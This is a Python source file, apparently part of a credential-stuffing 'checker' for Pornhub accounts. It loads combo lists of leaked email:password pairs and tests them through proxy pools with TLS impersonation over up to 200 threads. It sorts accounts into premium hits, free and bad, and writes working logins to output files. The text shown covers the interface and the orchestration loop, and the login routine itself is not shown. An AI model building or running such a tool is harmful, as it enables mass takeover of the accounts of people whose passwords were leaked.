        f"[dim]THROUGHPUT[/dim] [yellow]▸[/yellow] [bright_yellow]{pace:.1f}/s[/bright_yellow]",
    )
    markup = Text.from_markup(bar)
    markup.no_wrap = True
    top = Table.grid(padding=(0, 0), expand=True)
    top.add_column(ratio=1)
    top.add_row(header)
    top.add_row("[dim]" + ("─" * inner) + "[/dim]")
    top.add_row(meter)
    top.add_row(markup)
    banner = Panel(top, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))
    passing = (data["hit"] / data["done"] * 100) if data["done"] else 0.0
    invalid = (data["bad"] / data["done"] * 100) if data["done"] else 0.0
    metrics = Table.grid(padding=(0, 1), expand=True)
    metrics.add_column(style="bold", no_wrap=True)
    metrics.add_column(justify="right", no_wrap=True)
    metrics.add_column(style="dim", justify="right", no_wrap=True)
    metrics.add_row("[bright_yellow]★ HIT (PREMIUM)[/bright_yellow]", f"[bright_yellow]{data['hit']:,}[/bright_yellow]", f"({data['hit']/max(data['done'],1)*100:.1f}%)")
    metrics.add_row("[green]✓ FREE[/green]", f"[bright_green]{data['free']:,}[/bright_green]", f"({data['free']/max(data['done'],1)*100:.1f}%)")
    metrics.add_row("[red]✗ BAD[/red]", f"[bright_red]{data['bad']:,}[/bright_red]", f"({invalid:.1f}%)")
    metrics.add_row("[dim]◇ SKIP[/dim]", f"[dim]{data['skip']:,}[/dim]", f"({data['skip']/max(data['done'],1)*100:.1f}%)")
    stats = Table.grid(padding=(0, 0), expand=True)
    stats.add_column(ratio=1)
    stats.add_row("[bold yellow]◈ OUTCOME TELEMETRY[/bold yellow]")
    stats.add_row("[dim]──────────────────────────────[/dim]")
    stats.add_row(metrics)
    stats.add_row("[dim]──────────────────────────────[/dim]")
    stats.add_row(f"[dim]PREMIUM YIELD[/dim]  [yellow]▸[/yellow] [bright_white]{passing:.1f}% HIT[/bright_white]")
    config = Table.grid(padding=(0, 1), expand=True)
    config.add_column(style="dim", no_wrap=True)
    config.add_column(justify="right", no_wrap=True)
    config.add_row("THREADS", f"[yellow]{hands}[/yellow]")
    config.add_row("TIMEOUT", f"[white]{limit:.1f}s[/white]")
    config.add_row("ATTEMPTS", f"[white]{tries}[/white]")
    config.add_row("TLS PROFILES", f"[white]{len(profiles)}[/white]")
    config.add_row("IMPERSONATE", f"[white]{'ON' if swift else 'OFF'}[/white]")
    engine = Table.grid(padding=(0, 0), expand=True)
    engine.add_column(ratio=1)
    engine.add_row("[bold yellow]◈ ENGINE & CONFIG[/bold yellow]")
    engine.add_row("[dim]────────────────────[/dim]")
    engine.add_row(config)
    engine.add_row("[dim]────────────────────[/dim]")
    columns = Table(
        show_header=False,
        box=box.SIMPLE,
        border_style="dim",
        padding=(0, 1),
        expand=True,
    )
    columns.add_column(ratio=1)
    columns.add_column(ratio=1)
    columns.add_row(stats, engine)
    middle = Table.grid(padding=(0, 0), expand=True)
    middle.add_column(ratio=1)
    middle.add_row(columns)
    panel = Panel(middle, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))
    stream = Table.grid(padding=(0, 1), expand=True)
    stream.add_column(style="dim", width=7, justify="right", no_wrap=True)
    stream.add_column(width=3, justify="center", no_wrap=True)
    stream.add_column(ratio=1, no_wrap=True)
    for index, state, message in reversed(list(data["feed"])):
        if state == "hit":
            stream.add_row(f"{index:05d}", "[bright_yellow]★[/bright_yellow]", f"[bright_yellow]{message}[/bright_yellow]")
        elif state == "free":
            stream.add_row(f"{index:05d}", "[bright_green]✓[/bright_green]", f"[bright_green]{message}[/bright_green]")
        else:
            stream.add_row(f"{index:05d}", "[bright_red]✗[/bright_red]", f"[dim]{message}[/dim]")
    if not data["feed"]:
        stream.add_row("", "", "[dim]STREAM IDLE — WAITING FOR WORKER RESULTS...[/dim]")
    feed = Table.grid(padding=(0, 0), expand=True)
    feed.add_column(ratio=1)
    feed.add_row("[bold yellow]◈ LIVE COMBOS STREAM[/bold yellow]")
    feed.add_row("[dim]" + ("─" * inner) + "[/dim]")
    feed.add_row(stream)
    ticker = Panel(feed, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))
    root = Table.grid(padding=(0, 0), expand=False)
    root.add_column(justify="center")
    root.add_row(banner)
    root.add_row(panel)
    root.add_row(ticker)
    return Align.center(root)

def conclude(elapsed, unchecked):
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    done = data["done"]
    pace = done / max(elapsed, 0.001)
    minutes = int(elapsed // 60)
    seconds = elapsed % 60
    duration = f"{minutes:02d}m {seconds:04.1f}s" if minutes > 0 else f"{seconds:.2f}s"
    hits = (data["hit"] / max(done, 1)) * 100
    frees = (data["free"] / max(done, 1)) * 100
    bad = (data["bad"] / max(done, 1)) * 100
    skip = (data["skip"] / max(done, 1)) * 100
    interrupted = halt.is_set()
    badge = "[bold yellow]⚠ INTERRUPTED[/bold yellow]" if interrupted else "[bold bright_green]● COMPLETE[/bold bright_green]"
    border = "yellow" if interrupted else "bright_green"
    header = Table.grid(expand=True)
    header.add_column(justify="left", no_wrap=True)
    header.add_column(justify="right", no_wrap=True)
    header.add_row(
        "[bold yellow]◆  ꜱᴇꜱꜱɪᴏɴ ꜱᴜᴍᴍᴀʀʏ[/bold yellow]  [dim]•[/dim]  [white]ᴘᴏʀɴʜᴜʙ ᴀᴜᴅɪᴛ[/white]",
        badge,
    )
    metrics = Table.grid(padding=(0, 1), expand=True)
    metrics.add_column(style="bold", no_wrap=True)
    metrics.add_column(justify="right", no_wrap=True)
    metrics.add_column(style="dim", justify="right", width=9, no_wrap=True)
    metrics.add_row("[bright_yellow]★ HIT (PREMIUM)[/bright_yellow]", f"[bold bright_yellow]{data['hit']:,}[/bold bright_yellow]", f"({hits:5.1f}%)")
    metrics.add_row("[bright_green]✓ FREE ACCOUNTS[/bright_green]", f"[bold bright_green]{data['free']:,}[/bold bright_green]", f"({frees:5.1f}%)")
    metrics.add_row("[bright_red]✗ BAD / INVALID[/bright_red]", f"[bright_red]{data['bad']:,}[/bright_red]", f"({bad:5.1f}%)")
    metrics.add_row("[dim]◇ SKIPPED[/dim]", f"[dim]{data['skip']:,}[/dim]", f"({skip:5.1f}%)")
    if unchecked > 0:
        metrics.add_row("[cyan]↺ UNCHECKED SAVED[/cyan]", f"[cyan]{unchecked:,}[/cyan]", "[dim](queued)[/dim]")
    summary = Table.grid(padding=(0, 1), expand=True)
    summary.add_column(style="dim", no_wrap=True)
    summary.add_column(justify="right", no_wrap=True)
    summary.add_row("PROCESSED", f"[bright_white]{done:,}[/bright_white] [dim]/ {data['total']:,}[/dim]")
    summary.add_row("ELAPSED", f"[white]{duration}[/white]")
    summary.add_row("AVG SPEED", f"[bright_yellow]{pace:.1f} acc/s[/bright_yellow]")
    summary.add_row("PREMIUM YIELD", f"[bright_green]{hits:.1f}%[/bright_green]")
    summary.add_row("THREADS", f"[yellow]{hands}[/yellow]")
    split = Table(
        show_header=False,
        box=box.SIMPLE,
        border_style="dim",
        padding=(0, 1),
        expand=True,
    )
    split.add_column(ratio=1)
    split.add_column(ratio=1)
    split.add_row(metrics, summary)
    files = Table.grid(padding=(0, 1), expand=True)
    files.add_column(style="dim", width=12, no_wrap=True)
    files.add_column(style="white", no_wrap=True)
    files.add_row("HITS", "output/hits.txt")
    files.add_row("FREE", "output/free.txt")
    if unchecked > 0:
        files.add_row("UNCHECKED", "output/unchecked.txt")
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(split)
    shell.add_row(divider)
    shell.add_row(files)
    shell.add_row(divider)
    shell.add_row(Align.center(Text.from_markup(f"[magenta]{author}[/magenta]")))
    console.print()
    console.print(Align.center(Panel(shell, border_style=border, box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()

def pause(clear=False):
    width = min(84, max(64, console.width - 4))
    margin = max(0, (console.width - width) // 2)
    grid = Table.grid(expand=True)
    grid.add_column(justify="left", no_wrap=True)
    grid.add_column(justify="right", no_wrap=True)
    grid.add_row(
        "[bold yellow]◆  ᴀᴜᴅɪᴛ ʜᴇʟᴅ[/bold yellow]  [dim]•[/dim]  [white]ʀᴇᴠɪᴇᴡ ꜱᴜᴍᴍᴀʀʏ ᴀʙᴏᴠᴇ[/white]",
        "[dim][[/dim] [bold bright_yellow]ᴘʀᴇꜱꜱ ᴇɴᴛᴇʀ[/bold bright_yellow] [dim]][/dim]",
    )
    panel = Panel(grid, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))
    console.print(Align.center(panel))
    console.print()
    try:
        console.input(" " * margin + "[bold yellow]❯ [/bold yellow]")
    except (EOFError, KeyboardInterrupt):
        console.print()
        return
    if clear:
        wipe()

def elect():
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    options = [
        ("01", "ʙᴜɴᴅʟᴇ ᴄʜᴇᴄᴋ", "ꜱᴄᴀɴ ᴀ ᴡʜᴏʟᴇ ᴄᴏᴍʙᴏ ꜰɪʟᴇ ᴏꜰ ᴇᴍᴀɪʟ:ᴘᴀꜱꜱ ɪɴ ʙᴜʟᴋ", "ᴍᴀꜱꜱ"),
        ("02", "ꜱɪɴɢʟᴇ ᴄʜᴇᴄᴋ", "ᴠᴇʀɪꜰʏ ᴏɴᴇ ᴇᴍᴀɪʟ:ᴘᴀꜱꜱ ᴘᴀɪʀ, ᴛʏᴘᴇᴅ ʙʏ ʜᴀɴᴅ", "ꜱᴏʟᴏ"),
    ]
    header = Table.grid(expand=True)
    header.add_column(justify="left")
    header.add_column(justify="right")
    header.add_row(
        "[bold yellow]◆  ᴍᴏᴅᴇ ꜱᴇʟᴇᴄᴛɪᴏɴ[/bold yellow]  [dim]•[/dim]  [white]ᴄʜᴏᴏꜱᴇ ꜱᴄᴀɴ ᴛʏᴘᴇ[/white]",
        "[dim][[/dim] [yellow]2 ᴍᴏᴅᴇꜱ[/yellow] [dim]][/dim]",
    )
    ledger = Table(
        show_header=True,
        box=box.SIMPLE_HEAD,
        border_style="dim",
        header_style="bold yellow",
        padding=(0, 1),
        expand=True,
    )
    ledger.add_column("#", width=5, no_wrap=True)
    ledger.add_column("ᴍᴏᴅᴇ", width=18, no_wrap=True)
    ledger.add_column("ᴅᴇꜱᴄʀɪᴘᴛɪᴏɴ", ratio=1, no_wrap=True)
    ledger.add_column("ᴛᴀɢ", width=8, justify="right", no_wrap=True)
    for number, label, desc, tag in options:
        ledger.add_row(
            f"[yellow]{number}[/yellow]",
            f"[white]{label}[/white]",
            f"[dim]{desc}[/dim]",
            f"[bright_yellow]{tag}[/bright_yellow]",
        )
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(ledger)
    console.print()
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()
    margin = max(0, (console.width - width) // 2)
    while True:
        try:
            raw = console.input(" " * margin + "[bold yellow]❯ ᴍᴏᴅᴇ ❯ [/bold yellow]").strip()
        except (KeyboardInterrupt, EOFError):
            console.print()
            farewell()
            sys.stdout.flush()
            sys.stderr.flush()
            os._exit(0)
        if raw in ("1", "01"):
            return "bundle"
        if raw in ("2", "02"):
            return "single"
        console.print(" " * margin + "[bold red]✖ Invalid mode selection.[/bold red]")

def supply():
    width = min(84, max(64, console.width - 4))
    inner = width - 4
    header = Table.grid(expand=True)
    header.add_column(justify="left", no_wrap=True)
    header.add_column(justify="right", no_wrap=True)
    header.add_row(
        "[bold yellow]◆  ꜱɪɴɢʟᴇ ᴛᴀʀɢᴇᴛ[/bold yellow]  [dim]•[/dim]  [white]ᴍᴀɴᴜᴀʟ ᴄʀᴇᴅᴇɴᴛɪᴀʟ[/white]",
        "[dim][[/dim] [yellow]ᴏɴᴇ ᴘᴀɪʀ[/yellow] [dim]][/dim]",
    )
    body = Table.grid(padding=(0, 1), expand=True)
    body.add_column(ratio=1, no_wrap=True)
    body.add_row("[bold bright_white]ᴇɴᴛᴇʀ ᴀ ꜱɪɴɢʟᴇ ᴇᴍᴀɪʟ:ᴘᴀꜱꜱ ᴘᴀɪʀ ꜰᴏʀ ᴠᴇʀɪꜰɪᴄᴀᴛɪᴏɴ.[/bold bright_white]")
    body.add_row("")
    body.add_row("[bold yellow]✦ ꜰᴏʀᴍᴀᴛ[/bold yellow]")
    body.add_row("  [yellow]▸[/yellow] [white]ᴜꜱᴇʀ@ɢᴍᴀɪʟ.ᴄᴏᴍ:ᴘᴀꜱꜱᴡᴏʀᴅ[/white]")
    body.add_row("  [yellow]▸[/yellow] [white]ɴᴏ ꜱᴘᴀᴄᴇꜱ · ᴄᴀꜱᴇ-ꜱᴇɴꜱɪᴛɪᴠᴇ ᴘᴀꜱꜱᴡᴏʀᴅ[/white]")
    body.add_row("  [yellow]▸[/yellow] [white]ᴇxᴀᴍᴘʟᴇ :[/white] [dim]member@gmail.com:secret123[/dim]")
    body.add_row("")
    body.add_row("[dim yellow]ᴛʜᴇ ᴛᴀʀɢᴇᴛ ɢᴏᴇꜱ ᴛʜʀᴏᴜɢʜ ᴛʜᴇ ꜱᴀᴍᴇ ᴇɴɢɪɴᴇ ᴀꜱ ᴀ ʙᴜɴᴅʟᴇ ʟɪɴᴇ.[/dim yellow]")
    divider = "[dim]" + ("─" * inner) + "[/dim]"
    shell = Table.grid(padding=(0, 0), expand=True)
    shell.add_column(ratio=1)
    shell.add_row(header)
    shell.add_row(divider)
    shell.add_row(Padding(body, (1, 0)))
    console.print()
    console.print(Align.center(Panel(shell, border_style="yellow", box=box.ROUNDED, width=width, padding=(0, 1))))
    console.print()
    margin = max(0, (console.width - width) // 2)
    while True:
        try:
            raw = console.input(" " * margin + "[bold yellow]❯ ᴛᴀʀɢᴇᴛ ❯ [/bold yellow]").strip()
        except (KeyboardInterrupt, EOFError):
            console.print()
            farewell()
            sys.stdout.flush()
            sys.stderr.flush()
            os._exit(0)
        if not raw:
            continue
        if ":" not in raw:
            console.print(" " * margin + "[bold red]✖ Missing colon — format is email:pass.[/bold red]")
            continue
        email, _, password = raw.partition(":")
        if not email or not password:
            console.print(" " * margin + "[bold red]✖ Email and password cannot be empty.[/bold red]")
            continue
        return raw

def launch():
    global limit, hands, running
    running = False
    halt.clear()
    signal.signal(signal.SIGINT, abort)
    atexit.unregister(futures._python_exit)
    crest()
    kind = elect()
    wipe()
    crest()
    if kind == "bundle":
        target = select()
        if not target:
            return
        with open(target, "r", encoding="utf-8", errors="ignore") as handle:
            content = handle.read()
        combos = extract(content)
        if not combos:
            console.print(f"[{red}]No valid email:pass pairs found in {target.name}.[/{red}]")
            farewell()
            sys.stdout.flush()
            sys.stderr.flush()
            os._exit(1)
    else:
        item = supply()
        if not item:
            return
        combos = [item]
    proxies = route()
    pool = lender(proxies)
    while True:
        item = inquire("Threads", "1-200", "25")
        try:
            hands = int(item)
            if 1 <= hands <= 200:
                break
        except ValueError:
            pass
        console.print("[bold red]✖ Enter a thread count between 1 and 200.[/bold red]")
    timeout = limit
    folder = "output"
    os.makedirs(folder, exist_ok=True)
    hits = os.path.join(folder, "hits.txt")
    frees = os.path.join(folder, "free.txt")
    backlog = os.path.join(folder, "unchecked.txt")
    for name in (hits, frees, backlog):
        try:
            open(name, "w", encoding="utf-8").close()
        except Exception:
            pass
    data["total"] = len(combos)
    data["done"] = 0
    data["hit"] = 0
    data["free"] = 0
    data["bad"] = 0
    data["skip"] = 0
    data["start"] = time.time()
    data["status"] = "ACTIVE"
    data["feed"].clear()
    seen = {}
    queue = []
    queued = set()
    running = True
    with Live(gauge(), refresh_per_second=3, auto_refresh=False) as view:
        def refresh():
            previous = -1
            while not halt.is_set() and data["done"] < data["total"]:
                current = data["done"]
                if current != previous:
                    previous = current
                    with canvas:
                        if halt.is_set():
                            break
                        try:
                            view.update(gauge(), refresh=True)
                        except Exception:
                            break
                if halt.wait(0.25):
                    break

        job = threading.Thread(target=refresh, daemon=True)
        job.start()
        iterator = iter(combos)
        window = max(hands * 2, 10)
        workers = ThreadPoolExecutor(max_workers=hands)
        jobs = {}
        try:
            for _ in range(window):
                if halt.is_set():
                    break
                item = next(iterator, None)
                if item is None:
                    break
                jobs[workers.submit(audit, pool, item, timeout)] = item
            while jobs and not halt.is_set():
                done, _ = wait(list(jobs.keys()), timeout=0.05, return_when=FIRST_COMPLETED)
                if halt.is_set():
                    break
                for future in done:
                    jobs.pop(future, None)
                    if halt.is_set():
                        break
                    try:
                        combo, state, info = future.result()
                    except Exception:
                        continue
                    seen[combo] = state
                    with mutex:
                        data["done"] += 1
                        if state == "HIT":
                            data["hit"] += 1
                            data["feed"].append((data["done"], "hit", combo))
                            with open(hits, "a", encoding="utf-8") as handle:
                                handle.write(plate(combo, "HIT", info) + "\n\n")
                        elif state == "FREE":
                            data["free"] += 1
                            data["feed"].append((data["done"], "free", combo))
                            with open(frees, "a", encoding="utf-8") as handle:
                                handle.write(plate(combo, "FREE", info) + "\n\n")
                        elif state == "BAD":
                            data["bad"] += 1
                            data["feed"].append((data["done"], "bad", combo))
                        elif state == "SKIP":
                            data["skip"] += 1
                            if combo not in queued:
                                queued.add(combo)
                                queue.append(combo)
                    if not halt.is_set():
                        following = next(iterator, None)
                        if following is not None:
                            jobs[workers.submit(audit, pool, following, timeout)] = following
        finally:
            interrupted = halt.is_set()
            halt.set()
            for task in list(jobs.keys()):
                task.cancel()
            workers.shutdown(wait=False, cancel_futures=True)
            for combo in combos:
                if combo not in seen and combo not in queued:
                    queued.add(combo)
                    queue.append(combo)
            if queue:
                with open(backlog, "w", encoding="utf-8") as handle:
                    for combo in queue:
                        handle.write(combo + "\n")
            if data["done"] >= data["total"] and data["skip"] == 0:
                data["status"] = "COMPLETE"
            else:
                data["status"] = "INTERRUPTED"
            with canvas:
                try:
                    view.update(gauge(), refresh=True)
                except Exception:
                    pass
    elapsed = time.time() - data["start"]
    conclude(elapsed, len(queue))
    pause(not interrupted)
    farewell()
    sys.stdout.flush()
    sys.stderr.flush()
    os._exit(0)

if __name__ == "__main__":
    launch()